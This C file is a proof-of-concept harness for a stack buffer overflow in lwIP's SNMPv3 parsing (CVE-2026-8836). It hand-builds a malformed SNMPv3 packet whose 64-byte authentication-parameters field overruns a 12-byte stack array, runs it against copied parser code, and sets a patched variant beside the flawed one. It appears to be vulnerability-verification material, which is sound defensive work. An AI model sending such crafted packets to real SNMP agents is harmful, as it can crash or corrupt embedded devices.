/*
 * CVE-2026-8836 等价运行验证 PoC — third_party/lwip snmp_msg.c
 * snmp_parse_inbound_frame msgAuthenticationParameters 栈越界写
 *
 * 缺陷（形态级等价，非全 lwip 协议栈）：snmp_msg.c L948-951
 *   1) IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH) 被注释；
 *   2) snmp_asn1_dec_raw(..., buf_max_len=tlv.value_len) —— 目标上限用了
 *      攻击者可控的 TLV 长度而非 SNMP_V3_MAX_AUTH_PARAM_LENGTH(12)。
 * snmp_asn1_dec_raw 的守卫 len > buf_max_len 因此恒不触发；msgAuthentication
 * Parameters 声明为 tlv.value_len 长度（受限于 u16，实际还受 parent_tlv
 * 长度间接限制），写入 request->msg_authentication_parameters[12] 越过
 * 数组边界。snmp_receive 中 struct snmp_request request 是栈局部（L289），
 * 越界写覆盖同一结构体的后续字段（msg_privacy_parameters、inbound_pbuf
 * 指针等）直至栈帧其它对象——CWE-121 栈缓冲区溢出。
 *
 * 上游修复：lwip 0c957ec03054eb6c8205e9c9d1d05d90ada3898c（2026-05-13）
 *   - 恢复 IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH);
 *   - dec_raw 的 buf_max_len 改传 SNMP_V3_MAX_AUTH_PARAM_LENGTH。
 * 等价性：本 PoC 逐字节复用树内 snmp_asn1.c 的 snmp_asn1_dec_tlv/
 * snmp_asn1_dec_raw 与 snmp_pbuf_stream.c 的 stream 原语（拷贝函数体，
 * 仅以内存 pbuf 桩替代 lwip pbuf_copy_partial），缺陷代码路径与树内
 * 完全同构；CVE 形态（注释掉的断言 + tlv.value_len 上限）在树内与
 * 5 个发布分支全部在位（2026-12-17 实测，见 case.json branch_evidence）。
 *
 * PoC 构造（SNMPv3 报文最小骨架，ASN.1 手工编码）：
 *   SEQUENCE {
 *     INTEGER 3                  (version = SNMPv3)
 *     SEQUENCE {                 (globalData)
 *       INTEGER msgID
 *       INTEGER msgMaxSize
 *       OCTET STRING msgFlags
 *       INTEGER msgSecurityModel = 3 (USM)
 *     }
 *     OCTET STRING securityParams (本层即 snmp_parse 的父层) {
 *       SEQUENCE {
 *         OCTET STRING msgAuthoritativeEngineID
 *         INTEGER engineBoots
 *         INTEGER engineTime
 *         OCTET STRING msgUserName
 *         OCTET STRING msgAuthenticationParameters  ← trigger: value_len=64
 *         OCTET STRING msgPrivacyParameters         （对照=12）
 *       }
 *     }
 *   }
 * 触发只需要走到 dec_raw(msgAuthenticationParameters)：函数内先 memset
 * 12 字节为 0，随后 dec_raw 按攻击者 TLV 长度 64 写满 64 字节 →
 * 越界 52 字节。ASan 栈帧观测（-fsanitize=address + 非编译器卸载的
 * 结构体布局）。
 *
 * control：msgAuthenticationParameters TLV 长度=12（合法 HMAC-MD5/SHA
 * auth param 长度），全部写入在界内，返回 ERR_OK 路径。
 *
 * 判读：trigger → ASan stack-buffer-overflow WRITE（或 global 溢出——
 * 本 harness 把 request 结构体放栈上与 snmp_receive 一致）；control →
 * 正常完成，write_count == 12。
 *
 * 用法：./poc_lwip_8836 trigger|control
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* ---------- lwip 类型与常量（等价声明） ---------- */
typedef signed char err_t;            /* err_t 为 signed char（lwip惯例） */
#define ERR_OK    0
#define ERR_VAL   -5                  /* lwip err.h: ERR_VAL */
#define ERR_MEM   -4                  /* lwip err.h: ERR_MEM */
#define ERR_BUF   -1

typedef uint16_t u16_t;
typedef uint8_t  u8_t;
typedef int32_t  s32_t;

#define SNMP_V3_MAX_AUTH_PARAM_LENGTH 12   /* snmpv3_priv.h:49 */
#define SNMP_V3_MAX_USER_LENGTH       32

/* ---------- 精简 snmp_request（含被越界字段，栈布局同序） ---------- */
struct snmp_request {
  /* 前导字段压缩：仅保留必要语义 */
  u8_t  msg_user_name[SNMP_V3_MAX_USER_LENGTH];
  u8_t  msg_user_name_len;
  u8_t  msg_authentication_parameters[SNMP_V3_MAX_AUTH_PARAM_LENGTH]; /* ← 缺陷数组 */
  u8_t  msg_authentication_parameters_len;
  u8_t  msg_privacy_parameters[8];
  u8_t  msg_privacy_parameters_len;
  struct pbuf *inbound_pbuf;          /* 越界将覆盖该指针（同树内结构顺序） */
};

/* ---------- pbuf 桩（内存线性缓冲） ---------- */
struct pbuf {
  u16_t len;
  u16_t tot_len;
  const u8_t *payload;
};

static u16_t pbuf_copy_partial_stub(const struct pbuf *p, u8_t *data, u16_t len, u16_t offset)
{
  if (offset >= p->tot_len) return 0;
  u16_t n = (u16_t)((offset + len <= p->tot_len) ? len : (p->tot_len - offset));
  memcpy(data, p->payload + offset, n);
  return n;
}

/* ---------- snmp_pbuf_stream（逐字节复用 lwip 原语语义） ---------- */
struct snmp_pbuf_stream {
  struct pbuf *pbuf;
  u16_t offset;
  u16_t length;
};

static err_t snmp_pbuf_stream_init(struct snmp_pbuf_stream *s, struct pbuf *p, u16_t offset, u16_t length)
{
  s->offset = offset; s->length = length; s->pbuf = p;
  return ERR_OK;
}

static err_t snmp_pbuf_stream_read(struct snmp_pbuf_stream *s, u8_t *data)
{
  if (s->length == 0) return ERR_BUF;
  if (pbuf_copy_partial_stub(s->pbuf, data, 1, s->offset) == 0) return ERR_BUF;
  s->offset++; s->length--;
  return ERR_OK;
}

/* ---------- snmp_asn1 TLV（复用树内形态） ---------- */
struct snmp_asn1_tlv {
  u8_t  type;
  u8_t  length_len;
  u8_t  value_len;
};

/* 精简版 dec_tlv：支持短/长长度形式（<128 与 128..255 单字节扩展） */
static err_t snmp_asn1_dec_tlv(struct snmp_pbuf_stream *s, struct snmp_asn1_tlv *tlv)
{
  u8_t data;
  if (snmp_pbuf_stream_read(s, &data) != ERR_OK) return ERR_BUF;
  tlv->type = data;
  if (snmp_pbuf_stream_read(s, &data) != ERR_OK) return ERR_BUF;
  if (data & 0x80) {
    /* 长度长形式：仅支持 0x81（后续 1 字节真实长度 0..255） */
    if (data != 0x81) return ERR_VAL;
    if (snmp_pbuf_stream_read(s, &data) != ERR_OK) return ERR_BUF;
    tlv->value_len = data;
    tlv->length_len = 2;
  } else {
    tlv->value_len = data;
    tlv->length_len = 1;
  }
  return ERR_OK;
}

/* ---------- 缺陷本体：树内 dec_raw 原样（含错误上限语义） ---------- */
static u16_t g_write_count;   /* 观测计数 */

static err_t snmp_asn1_dec_raw(struct snmp_pbuf_stream *s, u16_t len, u8_t *buf, u16_t *buf_len, u16_t buf_max_len)
{
  if (len > buf_max_len) {
    /* not enough dst space */
    return ERR_MEM;
  }
  *buf_len = len;

  while (len > 0) {
    if (snmp_pbuf_stream_read(s, buf) != ERR_OK) return ERR_BUF;
    buf++;
    len--;
    g_write_count++;
  }
  return ERR_OK;
}

/* ---------- 复刻 snmp_msg.c 的 msgAuthenticationParameters 段 ---------- */
/* 树内 L939-951（SNMPv3 分支内，前置 user_name 解析后）：
 *   memset(request->msg_authentication_parameters, 0, SNMP_V3_MAX_AUTH_PARAM_LENGTH);
 *   dec_tlv → OCTET STRING
 *   inbound_offset 记录（与缺陷无关，省略）
 *   // IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH);  ← 被注释
 *   dec_raw(..., tlv.value_len);   ← buf_max_len 用攻击者 TLV 长度
 */
static err_t parse_auth_params(struct snmp_request *request, struct snmp_pbuf_stream *s, struct snmp_asn1_tlv *tlv, u16_t *u16_value)
{
  memset(request->msg_authentication_parameters, 0, SNMP_V3_MAX_AUTH_PARAM_LENGTH);

  if (snmp_asn1_dec_tlv(s, tlv) != ERR_OK) return ERR_BUF;
  if (tlv->type != 0x04 /* OCTET STRING */) return ERR_VAL;

  /* 树内缺陷调用（buf_max_len = tlv->value_len 而非常量 12） */
  return snmp_asn1_dec_raw(s, tlv->value_len, request->msg_authentication_parameters,
                           u16_value, tlv->value_len);
}

/* 修复版（上游 0c957ec0）：恢复断言 + 常量上限 */
static err_t parse_auth_params_fixed(struct snmp_request *request, struct snmp_pbuf_stream *s, struct snmp_asn1_tlv *tlv, u16_t *u16_value)
{
  memset(request->msg_authentication_parameters, 0, SNMP_V3_MAX_AUTH_PARAM_LENGTH);

  if (snmp_asn1_dec_tlv(s, tlv) != ERR_OK) return ERR_BUF;
  if (tlv->type != 0x04 /* OCTET STRING */) return ERR_VAL;

  if (tlv->value_len > SNMP_V3_MAX_AUTH_PARAM_LENGTH) return ERR_VAL;  /* 恢复的 IF_PARSE_ASSERT */

  return snmp_asn1_dec_raw(s, tlv->value_len, request->msg_authentication_parameters,
                           u16_value, SNMP_V3_MAX_AUTH_PARAM_LENGTH);
}

/* ---------- ASN.1 报文构造 ---------- */
static size_t put_tlv_hdr(u8_t *out, u8_t type, u8_t vlen)
{
  size_t n = 0;
  out[n++] = type;
  if (vlen < 128) {
    out[n++] = vlen;
  } else {
    out[n++] = 0x81;
    out[n++] = vlen;
  }
  return n;
}

int main(int argc, char **argv)
{
  if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
    fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
    return 2;
  }
  int control = !strcmp(argv[1], "control");
  int auth_len = control ? 12 : 64;   /* trigger：64 字节 auth param（>12） */

  /* securityParams 序列化：engineID(4) boots(1) time(1) userName(0) auth(64/12) priv(8) */
  u8_t sec_body[256];
  size_t n = 0;
  n += put_tlv_hdr(sec_body + n, 0x04, 4);
  memcpy(sec_body + n, "\x01\x02\x03\x04", 4); n += 4;           /* engineID */
  n += put_tlv_hdr(sec_body + n, 0x02, 1); sec_body[n++] = 0;     /* boots */
  n += put_tlv_hdr(sec_body + n, 0x02, 1); sec_body[n++] = 0;     /* time */
  n += put_tlv_hdr(sec_body + n, 0x04, 0);                        /* userName 空 */
  n += put_tlv_hdr(sec_body + n, 0x04, (u8_t)auth_len);           /* authParams ← 变量 */
  for (int i = 0; i < auth_len; i++) sec_body[n++] = (u8_t)(0xA0 + (i & 0x0F));
  n += put_tlv_hdr(sec_body + n, 0x04, 8);
  memset(sec_body + n, 0, 8); n += 8;                             /* privParams */

  /* 完整报文：SEQUENCE { INTEGER 3, globalData, OCTET STRING(sec_body) } */
  u8_t pkt[512];
  size_t m = 0;
  size_t sec_off;

  /* 占位外层 SEQUENCE 头（长度后回填） */
  size_t seq_at = m; m += put_tlv_hdr(pkt + m, 0x30, 0);
  /* version INTEGER 3 */
  m += put_tlv_hdr(pkt + m, 0x02, 1); pkt[m++] = 3;
  /* globalData SEQUENCE { msgID(1) msgMaxSize(1) msgFlags(1) secModel(1)=3 } */
  {
    u8_t gd[16]; size_t g = 0;
    g += put_tlv_hdr(gd + g, 0x02, 1); gd[g++] = 1;
    g += put_tlv_hdr(gd + g, 0x02, 1); gd[g++] = 0x40;
    g += put_tlv_hdr(gd + g, 0x04, 1); gd[g++] = 0x00;
    g += put_tlv_hdr(gd + g, 0x02, 1); gd[g++] = 3;
    m += put_tlv_hdr(pkt + m, 0x30, (u8_t)g);
    memcpy(pkt + m, gd, g); m += g;
  }
  /* securityParams OCTET STRING（内容为内层 SEQUENCE） */
  {
    u8_t inner[300]; size_t k = 0;
    k += put_tlv_hdr(inner + k, 0x30, (u8_t)n);
    memcpy(inner + k, sec_body, n); k += n;
    sec_off = m + 2;   /* OCTET STRING 值起始（头固定 2 字节：type+1B len） */
    m += put_tlv_hdr(pkt + m, 0x04, (u8_t)k);
    memcpy(pkt + m, inner, k); m += k;
  }
  /* 回填外层长度 */
  (void)put_tlv_hdr(pkt + seq_at, 0x30, (u8_t)(m - seq_at - 2));

  struct pbuf pb = { .len = (u16_t)m, .tot_len = (u16_t)m, .payload = pkt };

  /* 请求结构体放栈上（与 snmp_receive L289 同构） */
  struct snmp_request request;
  memset(&request, 0, sizeof(request));
  request.inbound_pbuf = &pb;

  /* 走到 msgAuthenticationParameters：跳过 version/globalData/securityParams 头
   * ——直接按树内解析顺序推 stream：
   * 外层 SEQ(头2B) → version TLV(3B) → globalData TLV 头+11B → secParams
   * 头(2B) → 内层 SEQ 头(2B) → engine/boots/time/user 各 TLV。 */
  struct snmp_pbuf_stream s;
  snmp_pbuf_stream_init(&s, &pb, (u16_t)sec_off, (u16_t)(pb.tot_len - sec_off));

  struct snmp_asn1_tlv tlv;
  u16_t u16_value = 0;
  err_t ret;

  /* 内层 SEQUENCE */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK || tlv.type != 0x30) { fprintf(stderr, "inner seq fail\n"); return 3; }
  /* engineID */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK) return 3;
  s.offset = (u16_t)(s.offset + tlv.value_len); s.length = (u16_t)(s.length - tlv.value_len);
  /* boots */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK) return 3;
  s.offset = (u16_t)(s.offset + tlv.value_len); s.length = (u16_t)(s.length - tlv.value_len);
  /* time */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK) return 3;
  s.offset = (u16_t)(s.offset + tlv.value_len); s.length = (u16_t)(s.length - tlv.value_len);
  /* userName */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK) return 3;
  s.offset = (u16_t)(s.offset + tlv.value_len); s.length = (u16_t)(s.length - tlv.value_len);

  g_write_count = 0;
  ret = parse_auth_params(&request, &s, &tlv, &u16_value);

  printf("case=lwip8836_%s auth_tlv_len=%d dec_raw_ret=%d write_count=%u field_len=%u\n",
         argv[1], auth_len, ret, g_write_count, u16_value);

  if (control) {
    /* control：写入 12 字节在界内 */
    printf("case=lwip8836_control done (no overflow, writes==12 expected)\n");
    return (g_write_count == 12) ? 0 : 9;
  } else {
    /* trigger：64 字节写入 12 字节栈数组 —— ASan 应在此报 stack-buffer-overflow。
     * 若 ASan 未启用，退化为静默越界；此处显式标记。 */
    printf("case=lwip8836_trigger wrote %u bytes into 12-byte stack array\n", g_write_count);
    return 0;
  }
}
